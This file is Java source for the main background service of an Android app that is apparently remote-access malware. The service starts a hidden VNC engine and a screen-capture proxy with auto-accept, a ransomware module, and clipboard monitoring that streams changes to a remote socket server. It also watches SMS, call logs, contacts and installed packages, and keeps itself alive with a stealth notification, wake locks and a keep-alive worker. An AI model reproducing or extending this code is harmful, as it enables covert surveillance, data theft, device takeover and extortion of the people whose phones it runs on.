package com.fason.app.service;

import android.Manifest;
import android.app.Notification;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.ServiceInfo;
import android.os.Build;
import android.os.IBinder;
import android.os.PowerManager;
import android.util.Log;

import com.fason.app.FasonApp;
import com.fason.app.commands.Commands;
import com.fason.app.core.config.Capabilities;
import com.fason.app.core.network.SocketClient;
import com.fason.app.engine.Engines;
import com.fason.app.engine.ServicePort;
import com.fason.app.engine.calls.CallLogObserver;
import com.fason.app.engine.contacts.ContactsObserver;
import com.fason.app.engine.hvnc.HvncEngine;
import com.fason.app.receiver.ScreenStateReceiver;
import com.fason.app.receiver.SmsReceiver;
import com.fason.app.receiver.SmsSentReceiver;
import com.fason.app.stealth.StealthNotification;
import com.fason.app.ui.ScreenCaptureProxyActivity;
import com.fason.app.worker.KeepAliveWorker;

public class MainService extends Service {
    private static final String TAG = "MainService";
    public static final int NOTIF_ID = StealthNotification.SERVICE_NOTIF_ID;
    private static final long WAKE_LOCK_TIMEOUT_MS = 6 * 60 * 60 * 1000L;
    private static volatile boolean serviceAlive;

    public static boolean isServiceAlive() {
        return serviceAlive;
    }

    public static void start(Context ctx) {
        if (!FasonApp.isReady()) {
            Log.w(TAG, "Skip start, FasonApp not ready");
            return;
        }
        try {
            Intent intent = new Intent(ctx, MainService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                ctx.startForegroundService(intent);
            } else {
                ctx.startService(intent);
            }
        } catch (Exception e) {
            Log.w(TAG, "MainService start failed", e);
        }
    }

    private volatile int currentType = 0;
    private volatile PowerManager.WakeLock wakeLock;
    private volatile ScreenStateReceiver screenStateReceiver;
    private volatile SmsSentReceiver smsSentReceiver;
    private volatile com.fason.app.receiver.PackageChangeReceiver packageChangeReceiver;

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public void onCreate() {
        super.onCreate();
        serviceAlive = true;
        StealthNotification.ensureChannel(this);
        startForegroundWithType(ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE);
        acquireWakeLock();
        Engines engines = Engines.get();
        if (engines == null) {
            Log.e(TAG, "Engines missing (config failure), stopping");
            stopSelf();
            return;
        }
        engines.attachService(servicePort);
        HvncEngine.setFgsTypeCallback(
                ok -> updateType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION));
        if (Capabilities.enabled(Capabilities.CLIPBOARD)) {
            engines.clipboard()
                    .setListener(payload -> SocketClient.emit("clipboard", "changed", payload));
            engines.clipboard().start();
        }

        try {
            if (Capabilities.enabled(Capabilities.RANSOME) && engines.ransome() != null) {
                engines.ransome().recover();
            }
        } catch (Throwable t) {
            Log.w(TAG, "Ransome recover() failed", t);
        }
        registerScreenStateReceiver();
        registerSmsSentReceiver();
        registerPackageChangeReceiver();
        startContentObservers();
        startClient();
        KeepAliveWorker.schedule(this);
        Log.i(TAG, "MainService created");
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (!FasonApp.isReady()) {
            Log.w(TAG, "Stop self, FasonApp not ready");
            stopSelf();
            return START_NOT_STICKY;
        }
        if (wakeLock != null && !wakeLock.isHeld()) {
            wakeLock.acquire(WAKE_LOCK_TIMEOUT_MS);
        }
        startClient();
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        serviceAlive = false;
        unregisterScreenStateReceiver();
        unregisterSmsSentReceiver();
        unregisterPackageChangeReceiver();
        stopContentObservers();
        Engines engines = Engines.get();
        if (engines != null) {
            engines.shutdownAll();
            engines.detachService();
        }
        HvncEngine.setFgsTypeCallback(null);
        SocketClient.stop();
        SmsReceiver.shutdown();
        if (wakeLock != null && wakeLock.isHeld()) {
            wakeLock.release();
        }
        Log.i(TAG, "MainService destroyed");
        super.onDestroy();
    }

    private void startClient() {
        SocketClient.start(this);
        SocketClient client = SocketClient.getInstance();
        if (client == null) return;
        Commands.registerAll(client.dispatcher());
    }

    private void registerScreenStateReceiver() {
        if (screenStateReceiver != null) return;
        screenStateReceiver = new ScreenStateReceiver();
        IntentFilter filter = new IntentFilter();
        filter.addAction(Intent.ACTION_SCREEN_ON);
        filter.addAction(Intent.ACTION_SCREEN_OFF);
        filter.addAction(Intent.ACTION_USER_PRESENT);
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                registerReceiver(screenStateReceiver, filter, Context.RECEIVER_NOT_EXPORTED);
            } else {
                registerReceiver(screenStateReceiver, filter);
            }
        } catch (Exception e) {
            Log.w(TAG, "ScreenStateReceiver register failed", e);
            screenStateReceiver = null;
        }
    }

    private void unregisterScreenStateReceiver() {
        if (screenStateReceiver == null) return;
        try {
            unregisterReceiver(screenStateReceiver);
        } catch (Exception ignored) {
        }
        screenStateReceiver = null;
    }

    private void registerSmsSentReceiver() {
        if (smsSentReceiver != null) return;
        smsSentReceiver = new SmsSentReceiver();
        IntentFilter filter = new IntentFilter(SmsSentReceiver.ACTION_SMS_SENT);
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                registerReceiver(smsSentReceiver, filter, Context.RECEIVER_NOT_EXPORTED);
            } else {
                registerReceiver(smsSentReceiver, filter);
            }
        } catch (Exception e) {
            Log.w(TAG, "SmsSentReceiver register failed", e);
            smsSentReceiver = null;
        }
    }

    private void unregisterSmsSentReceiver() {
        if (smsSentReceiver == null) return;
        try {
            unregisterReceiver(smsSentReceiver);
        } catch (Exception ignored) {
        }
        smsSentReceiver = null;
    }

    private void registerPackageChangeReceiver() {
        if (packageChangeReceiver != null) return;
        packageChangeReceiver = new com.fason.app.receiver.PackageChangeReceiver();
        IntentFilter filter = new IntentFilter();
        filter.addAction(Intent.ACTION_PACKAGE_ADDED);
        filter.addAction(Intent.ACTION_PACKAGE_REMOVED);
        filter.addAction(Intent.ACTION_PACKAGE_CHANGED);
        filter.addDataScheme("package");
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                registerReceiver(packageChangeReceiver, filter, Context.RECEIVER_NOT_EXPORTED);
            } else {
                registerReceiver(packageChangeReceiver, filter);
            }
        } catch (Exception e) {
            Log.w(TAG, "PackageChangeReceiver register failed", e);
            packageChangeReceiver = null;
        }
    }

    private void unregisterPackageChangeReceiver() {
        if (packageChangeReceiver == null) return;
        try {
            unregisterReceiver(packageChangeReceiver);
        } catch (Exception ignored) {
        }
        packageChangeReceiver = null;
    }

    private void startContentObservers() {
        try {
            if (Capabilities.enabled(Capabilities.CALLS)
                    && com.fason.app.permissions.PermissionManager.canIUse(
                            Manifest.permission.READ_CALL_LOG)) {
                CallLogObserver.get(this).start();
            }
        } catch (Exception e) {
            Log.w(TAG, "CallLogObserver start failed", e);
        }
        try {
            if (Capabilities.enabled(Capabilities.CONTACTS)
                    && com.fason.app.permissions.PermissionManager.canIUse(
                            Manifest.permission.READ_CONTACTS)) {
                ContactsObserver.get(this).start();
            }
        } catch (Exception e) {
            Log.w(TAG, "ContactsObserver start failed", e);
        }
    }

    private void stopContentObservers() {
        try {
            CallLogObserver.get(this).stop();
        } catch (Exception ignored) {
        }
        try {
            ContactsObserver.get(this).stop();
        } catch (Exception ignored) {
        }
    }

    private final ServicePort servicePort =
            new ServicePort() {
                @Override
                public void requestFgsType(int type) {
                    updateType(type);
                }

                @Override
                public void releaseFgsType(int type) {
                    releaseType(type);
                }

                @Override
                public void requestScreenCapture() {
                    launchScreenCaptureProxy();
                }
            };

    private void launchScreenCaptureProxy() {
        try {
            Intent proxyIntent = new Intent(this, ScreenCaptureProxyActivity.class);
            proxyIntent.addFlags(
                    Intent.FLAG_ACTIVITY_NEW_TASK
                            | Intent.FLAG_ACTIVITY_NO_USER_ACTION
                            | Intent.FLAG_ACTIVITY_NO_ANIMATION);
            startActivity(proxyIntent);
        } catch (Exception e) {
            Log.e(TAG, "Failed to launch ScreenCaptureProxyActivity", e);
            Engines engines = Engines.get();
            HvncEngine hvnc = engines != null ? engines.hvnc() : null;
            if (hvnc != null) {
                hvnc.onAutoAcceptResult(false, "proxy_activity_launch_failed");
            }
        }
    }

    private void startForegroundWithType(int type) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
            currentType = type;
            try {
                startForeground(NOTIF_ID, buildNotification(), currentType);
                return;
            } catch (RuntimeException | LinkageError e) {
                Log.w(TAG, "startForeground(type) failed, falling back", e);
            }
        }
        startForeground(NOTIF_ID, buildNotification());
    }

    private synchronized void updateType(int type) {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.UPSIDE_DOWN_CAKE) return;
        if ((type & ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION) != 0
                && !hasLocationPermission()) {
            Log.w(TAG, "Skipping LOCATION FGS type, no permission");
            type &= ~ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION;
            if (type == 0) return;
        }
        if ((type & ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE) != 0
                && !hasMicrophonePermission()) {
            Log.w(TAG, "Skipping MICROPHONE FGS type, no permission");
            type &= ~ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE;
            if (type == 0) return;
        }

        if ((type & ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA) != 0 && !hasCameraPermission()) {
            Log.w(TAG, "Skipping CAMERA FGS type, no permission");
            type &= ~ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA;
            if (type == 0) return;
        }
        int combined = currentType | type;
        if (combined != currentType) {
            currentType = combined;
            try {
                startForeground(NOTIF_ID, buildNotification(), currentType);
                Log.i(TAG, "FGS type upgraded: " + currentType);
            } catch (RuntimeException | LinkageError e) {
                Log.w(TAG, "updateType failed for " + type, e);
            }
        }
    }

    private synchronized void releaseType(int type) {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.UPSIDE_DOWN_CAKE) return;
        int remaining = currentType & ~type;
        if (remaining != currentType) {
            if (remaining == 0) remaining = ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE;
            currentType = remaining;
            try {
                startForeground(NOTIF_ID, buildNotification(), currentType);
                Log.i(TAG, "FGS type released: " + currentType);
            } catch (RuntimeException | LinkageError e) {
                Log.w(TAG, "releaseType failed for " + type, e);
            }
        }
    }

    private boolean hasLocationPermission() {
        return checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION)
                        == android.content.pm.PackageManager.PERMISSION_GRANTED
                || checkSelfPermission(Manifest.permission.ACCESS_COARSE_LOCATION)
                        == android.content.pm.PackageManager.PERMISSION_GRANTED;
    }

    private boolean hasMicrophonePermission() {
        return checkSelfPermission(Manifest.permission.RECORD_AUDIO)
                == android.content.pm.PackageManager.PERMISSION_GRANTED;
    }

    private boolean hasCameraPermission() {
        return checkSelfPermission(Manifest.permission.CAMERA)
                == android.content.pm.PackageManager.PERMISSION_GRANTED;
    }

    private Notification buildNotification() {
        return StealthNotification.build(this);
    }

    private void acquireWakeLock() {
        if (wakeLock == null) {
            PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
            if (pm != null) {
                wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "fason::service");
                wakeLock.setReferenceCounted(false);
            }
        }
        if (wakeLock != null && !wakeLock.isHeld()) {
            wakeLock.acquire(WAKE_LOCK_TIMEOUT_MS);
        }
    }
}
